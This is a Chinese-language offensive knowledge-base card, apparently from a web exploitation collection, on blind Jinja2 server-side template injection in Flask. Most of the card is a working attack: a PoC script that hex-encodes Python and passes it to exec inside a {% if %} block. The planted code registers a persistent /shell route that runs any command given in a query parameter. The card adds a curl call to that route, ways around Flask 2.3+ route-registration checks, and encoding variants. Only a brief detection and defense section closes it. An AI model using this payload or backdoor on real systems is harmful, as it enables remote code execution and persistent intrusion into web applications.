---
id: web-python-ssti-jinja2-blind-exec-hex-route-backdoor
title: Jinja2 无回显 SSTI：{%} 语句内 exec 十六进制编码的 Flask 源码动态注册 /shell 命令回显路由
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-statement-exec-hex-route-backdoor
tags:
- ssti
- jinja2
- flask
- blind
- route-backdoor
- hex-encoding
- noecho
- memshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V950
  verified_at: '2026-11-18T04:41:42+08:00'
  notes: 已对照原文与图 29-30 核对：{% if 1==lipsum['__globals__']['__builtins__']['exec']('\x66...') %}{% endif %} 十六进制源码与原文逐字节一致（解码即 from flask import current_app + @current_app.route('/shell',methods=['GET','POST']) + os.popen 回显视图），图 30 请求 /shell?cmd=calc 弹出计算器，链已打通。与既有 web-python-framework-flask-route-registration-memshell 区分成立：既有卡假设已取得 exec、只讲 Flask 3.x setupmethod/url_map 注册 API，本卡是 Jinja2 {%} 语句投递 + hex exec 的 SSTI 专用无回显出链；与 FastAPI add_api_route、noecho 参数 exec、源码回写、curl OOB 等 related 均不同链，force 成立。Flask 2.3+ setupmethod 提示已给出，正确；无受影响版本，未设置 affected_versions。已只抽读关键图（23/24/27-30），其余为字符串/解析流程背景图。
url: /docs/web/python/ssti/web-python-ssti-jinja2-blind-exec-hex-route-backdoor/
draft: false
kb_aliases:
- '{% endif %} 绕过 {{}}'
- exec 十六进制源码
- SSTI 写路由后门
- current_app.route 注册 /shell
- 无回显 SSTI 出链
---

## 一句话结论

当 SSTI 的 `{{ }}` 与 print 输出被封、且环境不回显命令结果时，可用 `{% if 1==lipsum['__globals__']['__builtins__']['exec']('\x66\x72...') %}{% endif %}` 在 Jinja 语句块内把十六进制编码的 Python 源码交给 `exec`；源码借 `current_app.route` 在原 Flask 应用上动态注册 `/shell?cmd=` 路由，随后直接请求该路由执行命令并拿到回显。

## 原理

- `{% ... %}` 是 Jinja2 的语句块，不需要渲染输出；即使 `{{ }}` 被过滤、页面无回显，语句块仍会执行。`{% if 1==exec(...) %}{% endif %}` 中 exec 返回 `None`，与 1 比较为假，块内无输出，但副作用（执行代码）已经发生。
- exec 的代码用十六进制转义写成一整个字符串（`\x66\x72\x6f\x6d...`），模板文本中不出现引号、下划线、关键字等敏感明文，绕过针对模板字符串的黑名单；Jinja2 解析器会把字符串字面量中的 `\xNN` 还原为真实字符后再交给 Python exec。
- 代码内容：`from flask import current_app` 取当前应用代理，再用 `@current_app.route('/shell', methods=['GET','POST'])` 注册一个视图，视图从 `request.args.get('cmd')` 取命令并用 `os.popen(cmd).read()` 返回输出。路由写进进程内的 `app.url_map`，后续请求即可直接调用。
- 与“一次性命令执行”相比，路由后门把一次性原语变成稳定的命令通道：即使模板入口随后被修复或过滤加强，已注册的路由仍驻留在进程中（直到重启）。
- 版本边界：Flask 2.3/3.x 对 `app.route/add_url_rule` 加了 `setupmethod` 检查，首个请求后调用会抛错；新版本上需要先把 `app._got_first_request` 重置为 `False` 或直接操作 `url_map`（参见 Flask 路由内存马卡）。

## 触发条件

- Jinja2 SSTI 且 `{% %}` 语句块未被过滤（或过滤规则只针对 `{{ }}`/print）。
- 通过 `lipsum`、`cycler`、`request` 等可达 `__globals__`/`__builtins__` 拿到 `exec`（或等价执行原语）。
- Flask 应用版本允许请求期注册路由（Flask 1.x/2.x 默认可；2.3+ 需配套绕过 setupmethod）。
- 攻击者能再次访问目标应用（路由后门需要后续请求触发）。

## 利用步骤

1. 先用 `{{7*7}}`、`{{request.method}}` 等确认 SSTI 与可用对象；若 `{{ }}` 被禁，直接测试 `{% if 1==1 %}ok{% endif %}` 是否被解析。
2. 将下述 Python 源码整体转成 `\xNN` 十六进制转义串。
3. 构造 `{% if 1==lipsum['__globals__']['__builtins__']['exec']('<hex>') %}{% endif %}` 并作为模板输入提交。
4. 访问 `/shell?cmd=id` 验证路由已注册并回显命令输出。
5. 用该路由执行后续命令；按授权范围清理或等待进程重启。

## PoC

```python
code = """from flask import current_app

@current_app.route('/shell', methods=['GET','POST'])
def shell():
    import os
    from flask import request
    cmd = request.args.get('cmd')
    rt = os.popen(cmd).read()
    return rt"""

hexstr = ''.join('\\x%02x' % b for b in code.encode())
payload = "{% if 1==lipsum['__globals__']['__builtins__']['exec']('%s') %%}{%% endif %%}" % hexstr
print(payload)
```

生成的 payload 形如：

```jinja
{% if 1==lipsum['__globals__']['__builtins__']['exec']('\x66\x72\x6f\x6d\x20\x66\x6c\x61\x73\x68...) %}{% endif %}
```

提交后访问：

```bash
curl 'http://target/shell?cmd=id'
```

Flask 2.3/3.x 上如注册失败，可先在代码中重置 `current_app._got_first_request = False` 再 `add_url_rule`（或直接向 `url_map` 添加 Rule 与 view_functions）。

## 变体与关联

- 编码变体：十六进制可换 base64（配合 `__import__('base64').b64decode`）或 `chr()` 拼接；重点是不在模板中留下敏感明文。
- 执行原语变体：`exec` 可换成从 `request` 参数取代码再 exec，或 `eval` 执行单表达式。
- 路由后门变体：也可用 `app.add_url_rule`、直接操作 `url_map`、覆盖已有视图函数等注册方式，见 Flask 路由注册内存马卡。
- 与无回显外带卡的区别：外带（DNS/HTTP/文件写入）适合一次性取数；本卡建立可复用的命令通道，适合交互式后续利用。
- 边界：`__builtins__`/`exec` 被沙箱移除、`{% %}` 被禁、Flask 新版本未绕过 setupmethod、应用重启后路由消失。

## 检测与防御

- 检测：模板输入中出现 `{%` 配合 `exec`、`__globals__`、`__builtins__`、`\xNN` 长串；运行期出现新增路由（`/shell` 等）与 `current_app.route` 调用；可疑 `/shell` 访问与命令参数。
- 防御：禁止用户输入进入模板；使用沙箱环境并移除 `__builtins__`/`exec`；对 `{%`/`{{` 与转义串做统一过滤；升级 Flask 并对运行期路由注册做监控；进程定期重启与完整性巡检。
